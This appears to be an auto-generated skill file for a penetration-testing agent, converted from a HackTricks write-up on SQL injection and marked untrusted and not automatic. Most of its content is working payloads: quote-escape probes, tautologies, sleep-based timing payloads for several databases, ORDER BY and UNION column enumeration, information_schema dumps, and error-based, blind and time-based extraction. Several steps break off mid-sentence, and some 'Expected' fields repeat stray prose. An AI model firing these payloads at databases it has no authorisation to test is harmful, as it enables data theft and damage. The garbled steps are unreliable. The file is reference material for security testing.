---
id: challenge-sql-injection-cb585d
name: SQL Injection
description: An SQL injection is a security flaw that allows attackers to interfere with database queries of an application. This vulnerability can enable attackers to view, modify, or delete data they shouldn't access, including information of other users or any data the application can access. Such actions may result in permanent changes to the application's functionality or content or even compromision of the server or denial of service.
category: web
triggers: [sql injection, sql_injection, unknown, sql, injection]
tools: [sqlmap, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-04893c6b4376
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# SQL Injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-04893c6b4376.json` (`TECH-84C0BFE8AA58C581`)
**Source validation:** `imported`

## When to use

- SQL Injection
- sql_injection
- Unknown

## Steps

### 1. Entry point detection

When a site appears to be vulnerable to SQL injection (SQLi) due to unusual server responses to SQLi-related inputs, the first step is to understand how to inject data into the query without disrupting it. This requires identifying the method to escape from the current context effectively. These are some useful examples: Then, you need to know how to fix the query so there isn't errors. In order to fix the query you can input data so the previous query accept the new data, or you can just input

**Expected:** [Nothing] ' " ` ') ") `) ')) ")) `))

### 2. Confirming with logical operations

A reliable method to confirm an SQL injection vulnerability involves executing a logical operation and observing the expected outcomes. For instance, a GET parameter such as ?username=Peter yielding identical content when modified to ?username=Peter' or '1'='1 indicates a SQL injection vulnerability. Similarly, the application of mathematical operations serves as an effective confirmation technique. For example, if accessing ?id=1 and ?id=2-1 produce the same result, it's indicative of SQL injec Documented artifact: page.asp?id=1 or 1=1 -- results in true page.asp?id=1' or 1=1 -- results in true page.asp?id=1" or 1=1 -- results in true page.asp?id=1 and 1=2 -- results in false

### 3. Confirming with Timing

In some cases you won't notice any change on the page you are testing. Therefore, a good way to discover blind SQL injections is making the DB perform actions and will have an impact on the time the page need to load.\ Therefore, the we are going to concat in the SQL query an operation that will take a lot of time to complete: In some cases the sleep functions won't be allowed. Then, instead of using those functions you could make the query perform complex operations that will take several secon

```bash
MySQL (string concat and logical ops)
1' + sleep(10)
1' and sleep(10)
1' && sleep(10)
1' | sleep(10)

PostgreSQL (only support string concat)
1' || pg_sleep(10)

MSQL
1' WAITFOR DELAY '0:0:10'

Oracle
1' AND [RANDNUM]=DBMS_PIPE.RECEIVE_MESSAGE('[RANDSTR]',[SLEEPTIME])
1' AND 123=DBMS_PIPE.RECEIVE_MESSAGE('ASD',10)

SQLite
1' AND [RANDNUM]=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB([SLEEPTIME]00000000/2))))
1' AND 123=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))
```

### 4. Identifying Back-end

The best way to identify the back-end is trying to execute functions of the different back-ends. You could use the _sleep_ functions of the previous section or these ones (table from payloadsallthethings: Also, if you have access to the output of the query, you could make it print the version of the database. {% hint style="info" %} A continuation we are going to discuss different methods to exploit different kinds of SQL Injection. We will use MySQL as example. {% endhint %}

**Expected:** ["conv('a',16,2)=conv('a',16,2)" ,"MYSQL"], ["connection_id()=connection_id()" ,"MYSQL"], ["crc32('MySQL')=crc32('MySQL')" ,"MYSQL"], ["BINARY_CHECKSUM(123)=BINARY_CHECKSUM(123)" ,"MSSQL"], ["@@CONNECTIONS>0" ,"MSSQL"], ["@@CONNECTIONS=@@CONNECTIONS" ,"MSSQL"], ["@@CPU_BUSY=@@CPU_BUSY" ,"MSSQL"], ["USER_ID(1)=USER_ID(1)" ,"MSSQL"], ["ROWNUM=ROWNUM" ,"ORACLE"], ["RAWTOHEX('AB')=RAWTOHEX('AB')" ,"ORACLE"], ["LNNVL(0=123)" ,"ORACLE"], ["5::int=5" ,"POSTGRESQL"], ["5::integer=5" ,"POSTGRESQL"], ["pg

### 5. Order/Group by

To determine the number of columns in a query, incrementally adjust the number used in ORDER BY or GROUP BY clauses until a false response is received. Despite the distinct functionalities of GROUP BY and ORDER BY within SQL, both can be utilized identically for ascertaining the query's column count. Documented artifact: 1' ORDER BY 1--+ #True 1' ORDER BY 2--+ #True 1' ORDER BY 3--+ #True 1' ORDER BY 4--+ #False - Query is only using 3 columns #-1' UNION SELECT 1,2,3--+ True

### 6. Order/Group by (command 2)

To determine the number of columns in a query, incrementally adjust the number used in ORDER BY or GROUP BY clauses until a false response is received. Despite the distinct functionalities of GROUP BY and ORDER BY within SQL, both can be utilized identically for ascertaining the query's column count. Documented artifact: 1' GROUP BY 1--+ #True 1' GROUP BY 2--+ #True 1' GROUP BY 3--+ #True 1' GROUP BY 4--+ #False - Query is only using 3 columns #-1' UNION SELECT 1,2,3--+ True

### 7. UNION SELECT

Select more and more null values until the query is correct: _You should use nullvalues as in some cases the type of the columns of both sides of the query must be the same and null is valid in every case._ Documented artifact: 1' UNION SELECT null-- - Not working 1' UNION SELECT null,null-- - Not working 1' UNION SELECT null,null,null-- - Worked

### 8. Extract database names, table names and column names

On the next examples we are going to retrieve the name of all the databases, the table name of a database, the column names of the table: _There is a different way to discover this data on every different database, but it's always the same methodology._ Documented artifact: #Database names -1' UniOn Select 1,2,gRoUp_cOncaT(0x7c,schema_name,0x7c) fRoM information_schema.schemata #Tables of a database -1' UniOn Select 1,2,3,gRoUp_cOncaT(0x7c,table_name,0x7C) fRoM information_schema.tables wHeRe table_schema=[database] #Column names -1' UniOn Select 1,2,3,gRoUp_cOncaT(0x7c,column_name,0x7C) fRoM information_schema.columns wHeRe table_name=[table name]

### 9. Exploiting Error based

If for some reason you cannot see the output of the query but you can see the error messages, you can make this error messages to ex-filtrate data from the database.\ Following a similar flow as in the Union Based exploitation you could manage to dump the DB. Documented artifact: (select 1 and row(1,1)>(select count(*),concat(CONCAT(@@VERSION),0x3a,floor(rand()*2))x from (select 1 union select 2)a group by x limit 1))

**Expected:** output of the query but you can see the error messages, you can make this error messages to ex-filtrate data from the database.

### 10. Exploiting Blind SQLi

In this case you cannot see the results of the query or the errors, but you can distinguished when the query return a true or a false response because there are different contents on the page.\ In this case, you can abuse that behaviour to dump the database char by char: Documented artifact: ?id=1 AND SELECT SUBSTR(table_name,1,1) FROM information_schema.tables = 'A'

**Expected:** return a true or a false response because there are different contents on the page.

### 11. Exploiting Error Blind SQLi

This is the same case as before but instead of distinguish between a true/false response from the query you can distinguish between an error in the SQL query or not (maybe because the HTTP server crashes). Therefore, in this case you can force an SQLerror each time you guess correctly the char: Documented artifact: AND (SELECT IF(1,(SELECT table_name FROM information_schema.tables),'a'))-- -

### 12. Exploiting Time Based SQLi

In this case there isn't any way to distinguish the response of the query based on the context of the page. But, you can make the page take longer to load if the guessed character is correct. We have already saw this technique in use before in order to confirm a SQLi vuln. Documented artifact: 1 and (select sleep(10) from users where SUBSTR(table_name,1,1) = 'A')#

## Placeholders to review

`MSQL`, `WAITFOR`, `DELAY`, `AND`, `RANDNUM`, `DBMS_PIPE`, `RECEIVE_MESSAGE`, `RANDSTR`, `SLEEPTIME`, `ASD`, `LIKE`, `ABCDEFG`, `UPPER`, `HEX`, `RANDOMBLOB`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
